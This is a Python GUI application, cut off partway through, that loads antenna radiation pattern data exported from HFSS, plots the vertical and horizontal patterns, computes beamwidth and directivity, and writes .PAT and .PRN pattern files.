# -*- coding: utf-8 -*-
"""
CTk PAT Converter — Arquivo | Array Vertical | Painéis Horizontais
"""

from __future__ import annotations

import os
import re
import math
import csv
import tkinter as tk
from io import StringIO
from tkinter import filedialog, messagebox
from typing import List, Tuple, Optional

import numpy as np
import customtkinter as ctk
import matplotlib
matplotlib.use("Agg")
from matplotlib.figure import Figure
from matplotlib.backends.backend_tkagg import FigureCanvasTkAgg

# ----------------------------- Constantes ----------------------------- #
C0 = 299_792_458.0  # m/s
NUM_RE = re.compile(r"^[+-]?(?:\d+(?:\.\d*)?|\.\d+)(?:[eE][+-]?\d+)?$")

def _is_float(s: str) -> bool:
    return bool(NUM_RE.match(s.strip().replace(",", ".")))

# ----------------------------- Parsing ----------------------------- #
def parse_hfss_csv(path: str) -> Tuple[np.ndarray, np.ndarray]:
    """
    Leitura robusta de CSV/TSV do HFSS (4 colunas). Ignora header e 2 primeiras colunas.
    Retorna (theta_deg, E_over_Emax_linear).
    """
    text = open(path, "r", encoding="utf-8", errors="ignore").read()
    sample = text[:4096]
    dialect = csv.Sniffer().sniff(sample, delimiters=",;\t ")
    reader = csv.reader(StringIO(text), dialect)
    rows = list(reader)
    if not rows:
        raise ValueError("Arquivo vazio.")
    # Se a primeira linha tiver letras, é header
    if any(ch.isalpha() for ch in "".join(rows[0])):
        rows = rows[1:]
    thetas: List[float] = []
    vals: List[float] = []
    for r in rows:
        if len(r) < 4:
            continue
        t_raw = r[2].strip().replace(",", ".")   # Theta [deg]
        v_raw = r[-1].strip().replace(",", ".")  # última coluna (E/Emax linear)
        if _is_float(t_raw) and _is_float(v_raw):
            t = float(t_raw)
            v = float(v_raw)
            if math.isfinite(t) and math.isfinite(v):
                thetas.append(t); vals.append(v)
    if not thetas:
        raise ValueError("Falha ao ler colunas Theta e valor (E/Emax) do CSV.")
    a = np.asarray(thetas, dtype=float)
    v = np.asarray(vals, dtype=float)
    order = np.argsort(a)
    return a[order], v[order]

def parse_generic_table(path: str) -> Tuple[np.ndarray, np.ndarray]:
    """Fallback p/ TXT/TSV com 2+ números/linha; se 3+, ignora primeiro (índice)."""
    angles: List[float] = []
    vals: List[float] = []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for raw in f:
            line = raw.strip()
            if not line:
                continue
            normalized = line.replace(",", ".")
            parts = re.split(r"[\t\s;,,]+", normalized)
            nums = [p for p in parts if _is_float(p)]
            if len(nums) < 2:
                continue
            if len(nums) >= 3:
                angle_deg = float(nums[1]); value = float(nums[2])
            else:
                angle_deg = float(nums[0]); value = float(nums[1])
            if math.isfinite(angle_deg) and math.isfinite(value):
                angles.append(angle_deg); vals.append(value)
    if not angles:
        raise ValueError("Nenhum dado numérico válido encontrado no arquivo.")
    a = np.asarray(angles, dtype=float)
    v = np.asarray(vals, dtype=float)
    order = np.argsort(a)
    return a[order], v[order]

def parse_auto(path: str) -> Tuple[np.ndarray, np.ndarray]:
    """Tenta HFSS CSV; se falhar, parse genérico."""
    try:
        return parse_hfss_csv(path)
    except Exception:
        return parse_generic_table(path)

# ----------------------------- Reamostragem ----------------------------- #
def _normalize_linear(values: np.ndarray, mode: str) -> np.ndarray:
    if mode == "none":
        return values
    if mode == "max":
        m = np.max(values) if values.size else 1.0
        return values / (m if m > 0 else 1.0)
    if mode == "rms":
        rms = float(np.sqrt(np.mean(values**2))) if values.size else 1.0
        return values / (rms if rms > 0 else 1.0)
    return values

def resample_vertical(angles_deg: np.ndarray, values: np.ndarray, norm: str = "none") -> Tuple[np.ndarray, np.ndarray]:
    tgt = np.round(np.arange(-90.0, 90.0 + 1e-9, 0.1), 1)
    mask = (angles_deg >= -90.0) & (angles_deg <= 90.0)
    if not np.any(mask):
        raise ValueError("Tabela vertical não cobre o intervalo [-90, 90] graus.")
    a = angles_deg[mask]; v = values[mask]
    a_u, idx = np.unique(a, return_inverse=True)
    v_acc = np.zeros_like(a_u); cnt = np.zeros_like(a_u)
    for i, vi in zip(idx, v):
        v_acc[i] += vi; cnt[i] += 1
    v_mean = v_acc / np.maximum(cnt, 1)
    v_tgt = np.interp(tgt, a_u, v_mean)
    v_tgt = _normalize_linear(v_tgt, norm)
    return tgt, v_tgt

def _wrap_to_180(a: np.ndarray) -> np.ndarray:
    return (a + 180.0) % 360.0 - 180.0

def resample_horizontal(angles_deg: np.ndarray, values: np.ndarray, norm: str = "none") -> Tuple[np.ndarray, np.ndarray]:
    a = _wrap_to_180(angles_deg); v = values.copy()
    order = np.argsort(a); a = a[order]; v = v[order]
    a_ext = np.concatenate([a, a[:1] + 360.0])
    v_ext = np.concatenate([v, v[:1]])
    tgt = np.arange(-180.0, 181.0, 1.0)
    t_adj = tgt.copy(); t_adj[t_adj < a_ext[0]] += 360.0
    v_tgt = np.interp(t_adj, a_ext, v_ext)
    v_tgt = _normalize_linear(v_tgt, norm)
    return tgt, v_tgt

# ----------------------------- Integração e Métricas ----------------------------- #
def simpson(y: np.ndarray, dx: float) -> float:
    """Simpson composta p/ passo uniforme (ajuste de último intervalo se n par)."""
    n = len(y)
    if n < 2:
        return 0.0
    if n % 2 == 0:
        s = simpson(y[:-1], dx)
        s += 0.5 * dx * (y[-2] + y[-1])
        return s
    s = y[0] + y[-1] + 4.0 * np.sum(y[1:-1:2]) + 2.0 * np.sum(y[2:-2:2])
    return s * dx / 3.0

def hpbw_deg(angles_deg: np.ndarray, e_lin: np.ndarray) -> float:
    """HPBW pelo cruzamento em -3 dB: |E|=sqrt(0.5)."""
    if len(angles_deg) < 3:
        return float("nan")
    e = e_lin / (np.max(e_lin) if np.max(e_lin) > 0 else 1.0)
    thr = math.sqrt(0.5)
    i0 = int(np.argmax(e))
    aL = None; aR = None
    # esquerda
    for i in range(i0, 0, -1):
        if e[i] >= thr and e[i-1] < thr:
            a1, a2 = angles_deg[i-1], angles_deg[i]
            y1, y2 = e[i-1], e[i]
            aL = a1 + (thr - y1) * (a2 - a1) / (y2 - y1)
            break
    # direita
    for i in range(i0, len(e)-1):
        if e[i] >= thr and e[i+1] < thr:
            a1, a2 = angles_deg[i], angles_deg[i+1]
            y1, y2 = e[i], e[i+1]
            aR = a1 + (thr - y1) * (a2 - a1) / (y2 - y1)
            break
    if aL is None or aR is None:
        return float("nan")
    return float(aR - aL)

def directivity_2d_cut(angles_deg: np.ndarray, e_lin: np.ndarray, span_deg: float) -> float:
    """Diretividade 2D do corte: D₂D = span_rad / ∫ P dθ, com P = (E/Emax)² e θ em rad."""
    e = e_lin / (np.max(e_lin) if np.max(e_lin) > 0 else 1.0)
    p = e * e
    ang_rad = np.deg2rad(angles_deg)
    if len(ang_rad) < 2:
        return float("nan")
    dx = float(ang_rad[1] - ang_rad[0])
    integral = simpson(p, dx)
    span_rad = math.radians(span_deg)
    if integral <= 0:
        return float("nan")
    return float(span_rad / integral)

# ----------------------------- Validação de Entrada ----------------------------- #
def validate_float(P):
    """Validação para campos de entrada numéricos"""
    if P == "" or P == "-" or P == "+":
        return True
    try:
        float(P)
        return True
    except ValueError:
        return False

def validate_int(P):
    """Validação para campos de entrada inteiros"""
    if P == "":
        return True
    try:
        int(P)
        return True
    except ValueError:
        return False

# ----------------------------- Helpers de exportação PAT ----------------------------- #
def write_pat_vertical_old_format(path: str, author: str, angles: np.ndarray, values: np.ndarray) -> None:
    """Escreve arquivo PAT no formato antigo para diagrama vertical (-90 a 90)"""
    with open(path, "w", encoding="utf-8", newline="\n") as f:
        f.write(f"Edited by {author}\n")
        f.write("98\n")
        f.write("1\n")
        f.write("0 0 0 1 0\n")
        f.write("voltage\n")
        for ang, val in zip(angles, values):
            f.write(f"{ang:.1f}\t{val:.4f}\t0\n")

def write_pat_horizontal_old_format(path: str, author: str, angles: np.ndarray, values: np.ndarray) -> None:
    """Escreve arquivo PAT no formato antigo para diagrama horizontal (-180 a 180)"""
    with open(path, "w", encoding="utf-8", newline="\n") as f:
        f.write(f"Edited by {author}\n")
        f.write("98\n")
        f.write("1\n")
        f.write("0 0 0 1 0\n")
        f.write("voltage\n")
        for ang, val in zip(angles, values):
            f.write(f"{ang:.0f}\t{val:.4f}\t0\n")

def write_pat_vertical_new_format(path: str, description: str, gain: float, num_antennas: int, 
                                angles: np.ndarray, values: np.ndarray) -> None:
    """Escreve arquivo PAT no novo formato para diagrama vertical (abas 2 e 3)"""
    # Converter para dB (valores positivos)
    values_db = 20 * np.log10(np.maximum(values, 1e-10))
    
    with open(path, "w", encoding="utf-8", newline="\n") as f:
        # Cabeçalho
        f.write(f"'{description}', {gain:.2f}, {num_antennas}\n")
        
        # Dados horizontais de 0 a 359 graus
        for angle in range(360):
            # Para ângulos > 180, converter para -180~180 para lookup
            if angle > 180:
                lookup_angle = angle - 360
            else:
                lookup_angle = angle
            
            # Interpolar valor - usando linear por padrão
            if angles[0] <= lookup_angle <= angles[-1]:
                # Interpolação direta se dentro do range
                value = np.interp(lookup_angle, angles, values_db)
            else:
                # Para ângulos fora do range, usar o valor mais próximo
                if lookup_angle < angles[0]:
                    value = values_db[0]
                else:
                    value = values_db[-1]
            
            f.write(f"{angle}, {value:.4f}\n")
        
        # Seção vertical
        f.write("999\n")
        f.write("1, 91\n")
        f.write("269,\n")
        
        # Dados verticais de 0 a -90 graus
        v_angles = np.arange(0, -91, -1)
        for ang in v_angles:
            # Interpolar valor do diagrama vertical
            if angles[0] <= ang <= angles[-1]:
                value = np.interp(ang, angles, values)
            else:
                if ang < angles[0]:
                    value = values[0]
                else:
                    value = values[-1]
            f.write(f"{ang:.1f}, {value:.4f}\n")

def write_pat_horizontal_new_format(path: str, description: str, gain: float, num_antennas: int,
                                  angles: np.ndarray, values: np.ndarray) -> None:
    """Escreve arquivo PAT no novo formato para diagrama horizontal (abas 2 e 3)"""
    # Converter para dB (valores positivos)
    values_db = 20 * np.log10(np.maximum(values, 1e-10))
    
    with open(path, "w", encoding="utf-8", newline="\n") as f:
        # Cabeçalho
        f.write(f"'{description}', {gain:.2f}, {num_antennas}\n")
        
        # Dados horizontais de 0 a 359 graus
        # Converter ângulos de entrada para 0-360
        source_angles = (angles + 360) % 360
        order = np.argsort(source_angles)
        source_angles_sorted = source_angles[order]
        source_values_sorted = values_db[order]
        
        for angle in range(360):
            value = np.interp(angle, source_angles_sorted, source_values_sorted, period=360)
            f.write(f"{angle}, {value:.4f}\n")
        
        # Seção vertical
        f.write("999\n")
        f.write("1, 91\n")
        f.write("269,\n")
        
        # Dados verticais de 0 a -90 graus (usando valores padrão)
        v_angles = np.arange(0, -91, -1)
        # Valores padrão decrescentes - pode ser ajustado conforme necessidade
        base_value = 1.0
        for i, ang in enumerate(v_angles):
            value = base_value * (1.0 - i/90)  # Decaimento linear
            f.write(f"{ang:.1f}, {value:.4f}\n")

# ----------------------------- Helpers de exportação PRN ----------------------------- #
def write_prn_file(path: str, name: str, make: str, frequency: float, freq_unit: str,
                  h_width: float, v_width: float, front_to_back: float, gain: float,
                  h_angles: np.ndarray, h_values: np.ndarray,
                  v_angles: np.ndarray, v_values: np.ndarray) -> None:
    """Escreve arquivo PRN no formato especificado"""
    # Converter para dB (valores positivos)
    h_values_db = 20 * np.log10(np.maximum(h_values, 1e-10))
    v_values_db = 20 * np.log10(np.maximum(v_values, 1e-10))
    
    with open(path, "w", encoding="utf-8", newline="\n") as f:
        # Cabeçalho
        f.write(f"NAME {name}\n")
        f.write(f"MAKE {make}\n")
        f.write(f"FREQUENCY {frequency:.2f} {freq_unit}\n")
        f.write(f"H_WIDTH {h_width:.2f}\n")
        f.write(f"V_WIDTH {v_width:.2f}\n")
        f.write(f"FRONT_TO_BACK {front_to_back:.2f}\n")
        f.write(f"GAIN {gain:.2f} dBi\n")
        f.write("TILT MECHANICAL\n")
        
        # Dados horizontais
        f.write("HORIZONTAL 360\n")
        for angle in range(360):
            # Converter ângulo para lookup no range -180~180
            if angle > 180:
                lookup_angle = angle - 360
            else:
                lookup_angle = angle
            
            # Interpolar valor
            value = np.interp(lookup_angle, h_angles, h_values_db)
            f.write(f"{angle}\t{value:.4f}\n")
        
        # Dados verticais
        f.write("VERTICAL 360\n")
        for angle in range(360):
            # Mapear 0-360 para -90~90
            lookup_angle = (angle * 180 / 360) - 90
            
            # Interpolar valor
            value = np.interp(lookup_angle, v_angles, v_values_db)
            f.write(f"{angle}\t{value:.4f}\n")

# ----------------------------- GUI ----------------------------- #
ctk.set_appearance_mode("Dark")
ctk.set_default_color_theme("blue")

class PATConverterApp(ctk.CTk):
    def __init__(self):
        super().__init__()
        self.title("PAT Converter — Arquivo | Array Vertical | Painéis Horizontais")
        self.geometry("1250x900")

        # Estado global (aba 1)
        self.base_name_var = tk.StringVar(value="xxx")
        self.author_var    = tk.StringVar(value="gecesar")
        self.norm_mode_var = tk.StringVar(value="none")   # none, max, rms
        self.output_dir: Optional[str] = None

        # Dados carregados (aba 1)
        self.v_angles = None; self.v_vals = None
        self.h_angles = None; self.h_vals = None

        # Tabview (3 abas)
        self.tabs = ctk.CTkTabview(self)
        self.tabs.pack(fill=ctk.BOTH, expand=True, padx=10, pady=10)

        self.tab_file = self.tabs.add("Arquivo")
        self.tab_vert = self.tabs.add("Composição Vertical")
        self.tab_horz = self.tabs.add("Composição Horizontal")

        self._build_tab_file()
        self._build_tab_vertical()
        self._build_tab_horizontal()

        # Status
        self.status = ctk.CTkLabel(self, text="Pronto.")
        self.status.pack(side=ctk.BOTTOM, fill=ctk.X, padx=12, pady=8)

    # ==================== ABA 1 — ARQUIVO ==================== #
    def _build_tab_file(self):
        top = ctk.CTkFrame(self.tab_file)
        top.pack(side=ctk.TOP, fill=ctk.X, padx=8, pady=8)

        ctk.CTkLabel(top, text="Base name:").pack(side=ctk.LEFT, padx=(6, 3))
        ctk.CTkEntry(top, textvariable=self.base_name_var, width=140).pack(side=ctk.LEFT)

        ctk.CTkLabel(top, text="Author:").pack(side=ctk.LEFT, padx=(14, 3))
        ctk.CTkEntry(top, textvariable=self.author_var, width=140).pack(side=ctk.LEFT)

        ctk.CTkLabel(top, text="Normalize:").pack(side=ctk.LEFT, padx=(14, 3))
        ctk.CTkOptionMenu(top, variable=self.norm_mode_var, values=["none", "max", "rms"]).pack(side=ctk.LEFT)

        ctk.CTkButton(top, text="Output dir…", command=self.choose_output_dir).pack(side=ctk.LEFT, padx=(14, 4))

        # Botões de exportação para aba 1
        export_frame = ctk.CTkFrame(top)
        export_frame.pack(side=ctk.LEFT, padx=(20, 0))
        ctk.CTkButton(export_frame, text="Export .PAT", command=self.export_all_pat, fg_color="#22aa66", width=100).pack(side=ctk.LEFT, padx=2)
        ctk.CTkButton(export_frame, text="Export .PRN", command=self.export_all_prn, fg_color="#aa6622", width=100).pack(side=ctk.LEFT, padx=2)

        loaders = ctk.CTkFrame(self.tab_file)
        loaders.pack(side=ctk.TOP, fill=ctk.X, padx=8, pady=(0, 8))
        ctk.CTkButton(loaders, text="Carregar VRP (CSV/TXT)…", command=self.load_vertical).pack(side=ctk.LEFT, padx=6)
        ctk.CTkButton(loaders, text="Carregar HRP (CSV/TXT)…", command=self.load_horizontal).pack(side=ctk.LEFT, padx=6)
        ctk.CTkButton(loaders, text="Limpar", command=self.clear_all).pack(side=ctk.LEFT, padx=6)

        # Frame para gráficos e tabelas
        plots_tables = ctk.CTkFrame(self.tab_file)
        plots_tables.pack(side=ctk.TOP, fill=ctk.BOTH, expand=True, padx=8, pady=8)
        
        # Frame para vertical (gráfico + tabela)
        v_frame = ctk.CTkFrame(plots_tables)
        v_frame.pack(side=ctk.LEFT, fill=ctk.BOTH, expand=True, padx=6, pady=6)
        
        # Gráfico vertical
        self.fig_v1 = Figure(figsize=(6, 3.5), dpi=100)
        self.ax_v1 = self.fig_v1.add_subplot(111)
        self.ax_v1.set_title("Vertical (VRP) — planar")
        self.ax_v1.set_xlabel("Theta [deg]")
        self.ax_v1.set_ylabel("E/Emax (linear)")
        self.ax_v1.grid(True, alpha=0.3)
        self.canvas_v1 = FigureCanvasTkAgg(self.fig_v1, master=v_frame)
        self.canvas_v1.get_tk_widget().pack(side=ctk.TOP, fill=ctk.BOTH, expand=True, padx=6, pady=6)
        
        # Tabela de dados vertical
        v_table_frame = ctk.CTkFrame(v_frame)
        v_table_frame.pack(side=ctk.TOP, fill=ctk.BOTH, padx=6, pady=6)
        
        ctk.CTkLabel(v_table_frame, text="Tabela de Dados - Vertical", 
                    font=ctk.CTkFont(weight="bold")).pack(pady=5)
        
        self.v_table = ctk.CTkTextbox(v_table_frame, height=150)
        self.v_table.pack(side=ctk.TOP, fill=ctk.BOTH, expand=True, padx=6, pady=6)
        
        # Frame para horizontal (gráfico + tabela)
        h_frame = ctk.CTkFrame(plots_tables)
        h_frame.pack(side=ctk.RIGHT, fill=ctk.BOTH, expand=True, padx=6, pady=6)
        
        # Gráfico horizontal
        self.fig_h1 = Figure(figsize=(6, 3.5), dpi=100)
        self.ax_h1 = self.fig_h1.add_subplot(111, projection="polar")
        self.ax_h1.set_title("Horizontal (HRP) — polar")
        self.ax_h1.grid(True, alpha=0.3)
        self.canvas_h1 = FigureCanvasTkAgg(self.fig_h1, master=h_frame)
        self.canvas_h1.get_tk_widget().pack(side=ctk.TOP, fill=ctk.BOTH, expand=True, padx=6, pady=6)
        
        # Tabela de dados horizontal
        h_table_frame = ctk.CTkFrame(h_frame)
        h_table_frame.pack(side=ctk.TOP, fill=ctk.BOTH, padx=6, pady=6)
        
        ctk.CTkLabel(h_table_frame, text="Tabela de Dados - Horizontal", 
                    font=ctk.CTkFont(weight="bold")).pack(pady=5)
        
        self.h_table = ctk.CTkTextbox(h_table_frame, height=150)
        self.h_table.pack(side=ctk.TOP, fill=ctk.BOTH, expand=True, padx=6, pady=6)

        # Seção de metadados para PRN
        prn_meta_frame = ctk.CTkFrame(self.tab_file)
        prn_meta_frame.pack(side=ctk.TOP, fill=ctk.X, padx=8, pady=8)
        
        ctk.CTkLabel(prn_meta_frame, text="Metadados para .PRN", font=ctk.CTkFont(weight="bold")).pack(pady=(4, 8))
        
        meta_grid = ctk.CTkFrame(prn_meta_frame)
        meta_grid.pack(fill=ctk.X, padx=8, pady=4)
        
        # Linha 1
        row1 = ctk.CTkFrame(meta_grid)
        row1.pack(fill=ctk.X, pady=2)
        ctk.CTkLabel(row1, text="Nome:", width=80).pack(side=ctk.LEFT, padx=4)
        self.prn_name = ctk.CTkEntry(row1, width=150)
        self.prn_name.pack(side=ctk.LEFT, padx=4)
        self.prn_name.insert(0, "ANTENA_FM")
        
        ctk.CTkLabel(row1, text="Fabricante:", width=80).pack(side=ctk.LEFT, padx=4)
        self.prn_make = ctk.CTkEntry(row1, width=150)
        self.prn_make.pack(side=ctk.LEFT, padx=4)
        self.prn_make.insert(0, "RFS")
        
        # Linha 2
        row2 = ctk.CTkFrame(meta_grid)
        row2.pack(fill=ctk.X, pady=2)
        ctk.CTkLabel(row2, text="Frequência:", width=80).pack(side=ctk.LEFT, padx=4)
        self.prn_freq = ctk.CTkEntry(row2, width=80)
        self.prn_freq.pack(side=ctk.LEFT, padx=4)
        self.prn_freq.insert(0, "99.50")
        
        self.prn_freq_unit = ctk.CTkOptionMenu(row2, values=["MHz", "GHz"], width=70)
        self.prn_freq_unit.pack(side=ctk.LEFT, padx=4)
        
        ctk.CTkLabel(row2, text="Ganho (dBi):", width=80).pack(side=ctk.LEFT, padx=4)
        self.prn_gain = ctk.CTkEntry(row2, width=80)
        self.prn_gain.pack(side=ctk.LEFT, padx=4)
        self.prn_gain.insert(0, "2.77")
        
        # Linha 3
        row3 = ctk.CTkFrame(meta_grid)
        row3.pack(fill=ctk.X, pady=2)
        ctk.CTkLabel(row3, text="H_WIDTH:", width=80).pack(side=ctk.LEFT, padx=4)
        self.prn_h_width = ctk.CTkEntry(row3, width=80)
        self.prn_h_width.pack(side=ctk.LEFT, padx=4)
        self.prn_h_width.insert(0, "65.0")
        
        ctk.CTkLabel(row3, text="V_WIDTH:", width=80).pack(side=ctk.LEFT, padx=4)
        self.prn_v_width = ctk.CTkEntry(row3, width=80)
        self.prn_v_width.pack(side=ctk.LEFT, padx=4)
        self.prn_v_width.insert(0, "45.0")
        
        ctk.CTkLabel(row3, text="F/B Ratio:", width=80).pack(side=ctk.LEFT, padx=4)
        self.prn_fb_ratio = ctk.CTkEntry(row3, width=80)
        self.prn_fb_ratio.pack(side=ctk.LEFT, padx=4)
        self.prn_fb_ratio.insert(0, "25.0")

    def choose_output_dir(self):
        d = filedialog.askdirectory(title="Escolha a pasta de saída para .pat")
        if d:
            self.output_dir = d
            self._set_status(f"Output dir: {d}")

    def load_vertical(self):
        path = filedialog.askopenfilename(title="Selecione VRP (CSV/TXT)",
                                          filetypes=[('CSV/TXT', '*.csv *.tsv *.txt *.dat *.*')])
        if not path:
            return
        try:
            a, v = parse_auto(path)
            self.v_angles, self.v_vals = a, v
            # mostra não reamostrado aqui; export faz reamostragem
            self._plot_vertical_file(a, v)
            self._set_status(f"VRP carregado ({len(a)} amostras): {os.path.basename(path)}")
        except Exception as e:
            messagebox.showerror("Erro ao carregar VRP", str(e))

    def load_horizontal(self):
        path = filedialog.askopenfilename(title="Selecione HRP (CSV/TXT)",
                                          filetypes=[('CSV/TXT', '*.csv *.tsv *.txt *.dat *.*')])
        if not path:
            return
        try:
            a, v = parse_auto(path)
            self.h_angles, self.h_vals = a, v
            self._plot_horizontal_file(a, v)
            self._set_status(f"HRP carregado ({len(a)} amostras): {os.path.basename(path)}")
        except Exception as e:
            messagebox.showerror("Erro ao carregar HRP", str(e))

    def clear_all(self):
        self.v_angles = self.v_vals = None
        self.h_angles = self.h_vals = None
        self.ax_v1.cla(); self.ax_v1.set_title("Vertical (VRP) — planar"); self.ax_v1.set_xlabel("Theta [deg]"); self.ax_v1.set_ylabel("E/Emax (linear)"); self.ax_v1.grid(True, alpha=0.3); self.canvas_v1.draw()
        self.ax_h1.cla(); self.ax_h1 = self.fig_h1.add_subplot(111, projection="polar"); self.ax_h1.set_title("Horizontal (HRP) — polar"); self.ax_h1.grid(True, alpha=0.3); self.canvas_h1.draw()
        self.v_table.delete("1.0", tk.END)
        self.h_table.delete("1.0", tk.END)
        self._set_status("Limpo.")

    def export_all_pat(self):
        """Exporta arquivos .PAT para VRP e HRP no formato antigo"""
        base = self.base_name_var.get().strip() or "xxx"
        author = self.author_var.get().strip() or "gecesar"
        norm = self.norm_mode_var.get()
        out_dir = self.output_dir or os.getcwd()

        if self.v_angles is not None:
            ang_v, val_v = resample_vertical(self.v_angles, self.v_vals, norm=norm)
            path_v = os.path.join(out_dir, f"{base}_VRP.pat")
            write_pat_vertical_old_format(path_v, author, ang_v, val_v)
            self._set_status(f"VRP .PAT exportado: {path_v}")

        if self.h_angles is not None:
            ang_h, val_h = resample_horizontal(self.h_angles, self.h_vals, norm=norm)
            path_h = os.path.join(out_dir, f"{base}_HRP.pat")
            write_pat_horizontal_old_format(path_h, author, ang_h, val_h)
            self._set_status(f"HRP .PAT exportado: {path_h}")

    def export_all_prn(self):
        """Exporta arquivo .PRN combinando VRP e HRP"""
        if self.v_angles is None or self.h_angles is None:
            messagebox.showwarning("Dados incompletos", "Carregue ambos VRP e HRP para exportar .PRN")
            return
            
        try:
            # Coletar metadados
            name = self.prn_name.get().strip() or "ANTENA_FM"
            make = self.prn_make.get().strip() or "RFS"
            freq = float(self.prn_freq.get() or "99.50")
            freq_unit = self.prn_freq_unit.get()
            gain = float(self.prn_gain.get() or "2.77")
            h_width = float(self.prn_h_width.get() or "65.0")
            v_width = float(self.prn_v_width.get() or "45.0")
            fb_ratio = float(self.prn_fb_ratio.get() or "25.0")
            
            # Reamostrar dados
            v_angles, v_vals = resample_vertical(self.v_angles, self.v_vals, self.norm_mode_var.get())
            h_angles, h_vals = resample_horizontal(self.h_angles, self.h_vals, self.norm_mode_var.get())
            
            # Pedir local para salvar
            file_path = filedialog.asksaveasfilename(
                defaultextension=".prn",
                filetypes=[("PRN files", "*.prn"), ("All files", "*.*")],
                title="Salvar arquivo .PRN"
            )
            
            if not file_path:
                return
                
            # Escrever arquivo
            write_prn_file(file_path, name, make, freq, freq_unit, h_width, v_width, 
                          fb_ratio, gain, h_angles, h_vals, v_angles, v_vals)
            
            self._set_status(f"Arquivo .PRN exportado: {file_path}")
            
        except Exception as e:
            messagebox.showerror("Erro ao exportar .PRN", str(e))

    def _plot_vertical_file(self, angles: np.ndarray, values: np.ndarray):
        self.ax_v1.cla()
        self.ax_v1.set_title("Vertical (VRP) — planar")
        self.ax_v1.set_xlabel("Theta [deg]")
        self.ax_v1.set_ylabel("E/Emax (linear)")
        self.ax_v1.grid(True, alpha=0.3)
        self.ax_v1.plot(angles, values, linewidth=1.2)
        self.ax_v1.set_xlim([-90, 90])
        self.canvas_v1.draw()
        
        # Atualizar tabela
        self._update_vertical_table(angles, values)

    def _plot_horizontal_file(self, angles: np.ndarray, values: np.ndarray):
        self.ax_h1.cla(); self.ax_h1 = self.fig_h1.add_subplot(111, projection="polar")
        self.ax_h1.set_title("Horizontal (HRP) — polar")
        self.ax_h1.grid(True, alpha=0.3)
        ang_wrapped = (angles + 360.0) % 360.0
        theta = np.deg2rad(ang_wrapped)
        self.ax_h1.plot(theta, values, linewidth=1.1)
        self.canvas_h1.draw()
        
        # Atualizar tabela
        self._update_horizontal_table(angles, values)

    def _update_vertical_table(self, angles: np.ndarray, values: np.ndarray):
        """Atualiza tabela de dados vertical"""
        self.v_table.delete("1.0", tk.END)
        
        # Mostrar amostras reduzidas para caber na tabela
        step = max(1, len(angles) // 20)  # Mostrar ~20 amostras
        self.v_table.insert(tk.END, "Ângulo\tValor\n")
        self.v_table.insert(tk.END, "-------\t-------\n")
        
        for i in range(0, len(angles), step):
            ang = angles[i]
            val = values[i]
            self.v_table.insert(tk.END, f"{ang:.1f}°\t{val:.4f}\n")

    def _update_horizontal_table(self, angles: np.ndarray, values: np.ndarray):
        """Atualiza tabela de dados horizontal"""
        self.h_table.delete("1.0", tk.END)
        
        # Mostrar amostras reduzidas para caber na tabela
        step = max(1, len(angles) // 20)  # Mostrar ~20 amostras
        self.h_table.insert(tk.END, "Ângulo\tValor\n")
        self.h_table.insert(tk.END, "-------\t-------\n")
        
        for i in range(0, len(angles), step):
            ang = angles[i]
            val = values[i]
            self.h_table.insert(tk.END, f"{ang:.0f}°\t{val:.4f}\n")

    # ==================== ABA 2 — COMPOSIÇÃO VERTICAL ==================== #
    def _build_tab_vertical(self):
        # Frame principal dividido em entrada e gráfico
        main_frame = ctk.CTkFrame(self.tab_vert)
        main_frame.pack(fill=ctk.BOTH, expand=True, padx=8, pady=8)
        
        # Frame de entrada à esquerda
        input_frame = ctk.CTkFrame(main_frame)
        input_frame.pack(side=ctk.LEFT, fill=ctk.Y, padx=(0, 8), pady=8)
        
        # Frame do gráfico à direita
        plot_frame = ctk.CTkFrame(main_frame)
        plot_frame.pack(side=ctk.RIGHT, fill=ctk.BOTH, expand=True, padx=8, pady=8)

        # Título
        ctk.CTkLabel(input_frame, text="Parâmetros do Array Vertical", 
                    font=ctk.CTkFont(weight="bold")).pack(pady=(8, 12))

        # Validação para campos numéricos
        vcmd_float = (self.register(validate_float), '%P')
        vcmd_int = (self.register(validate_int), '%P')

        # Parâmetros organizados verticalmente
        self.vert_N      = tk.StringVar(value="4")
        self.vert_freq   = tk.StringVar(value="0.9")
        self.vert_funit  = tk.StringVar(value="GHz")
        self.vert_beta   = tk.StringVar(value="0.0")
        self.vert_level  = tk.StringVar(value="1.0")
        self.vert_space  = tk.StringVar(value="0.5")
        self.vert_norm   = tk.StringVar(value="max")

        # Parâmetros de exportação
        self.vert_desc   = tk.StringVar(value="Array Vertical")
        self.vert_gain   = tk.StringVar(value="0.0")
        self.vert_num_antennas = tk.StringVar(value="4")

        def create_param_row(parent, label, variable, values=None, width=120, validate=None):
            row = ctk.CTkFrame(parent)
            row.pack(fill=ctk.X, padx=8, pady=4)
            ctk.CTkLabel(row, text=label, width=100).pack(side=ctk.LEFT)
            if values:
                widget = ctk.CTkOptionMenu(row, variable=variable, values=values, width=width)
            else:
                if validate == "float":
                    widget = ctk.CTkEntry(row, textvariable=variable, width=width, validate="key", validatecommand=vcmd_float)
                elif validate == "int":
                    widget = ctk.CTkEntry(row, textvariable=variable, width=width, validate="key", validatecommand=vcmd_int)
                else:
                    widget = ctk.CTkEntry(row, textvariable=variable, width=width)
            widget.pack(side=ctk.RIGHT, padx=(8, 0))
            return widget

        create_param_row(input_frame, "N antenas:", self.vert_N, validate="int")
        
        freq_row = ctk.CTkFrame(input_frame)
        freq_row.pack(fill=ctk.X, padx=8, pady=4)
        ctk.CTkLabel(freq_row, text="Frequência:", width=100).pack(side=ctk.LEFT)
        ctk.CTkEntry(freq_row, textvariable=self.vert_freq, width=80, validate="key", 
                    validatecommand=vcmd_float).pack(side=ctk.LEFT, padx=(8, 4))
        ctk.CTkOptionMenu(freq_row, variable=self.vert_funit, values=["Hz","kHz","MHz","GHz"], width=70).pack(side=ctk.LEFT)
        
        create_param_row(input_frame, "β [deg/elem]:", self.vert_beta, validate="float")
        create_param_row(input_frame, "Nível (amp.):", self.vert_level, validate="float")
        create_param_row(input_frame, "Esp. d [m]:", self.vert_space, validate="float")
        create_param_row(input_frame, "Normalizar:", self.vert_norm, ["none","max","rms"])

        # Seção de exportação
        export_frame = ctk.CTkFrame(input_frame)
        export_frame.pack(fill=ctk.X, padx=8, pady=12)
        ctk.CTkLabel(export_frame, text="Exportação", font=ctk.CTkFont(weight="bold")).pack(pady=(4, 8))
        
        create_param_row(export_frame, "Descrição:", self.vert_desc)
        create_param_row(export_frame, "Ganho [dB]:", self.vert_gain, validate="float")
        create_param_row(export_frame, "Nº Antenas:", self.vert_num_antennas, validate="int")

        # Botões de exportação
        btn_frame = ctk.CTkFrame(input_frame)
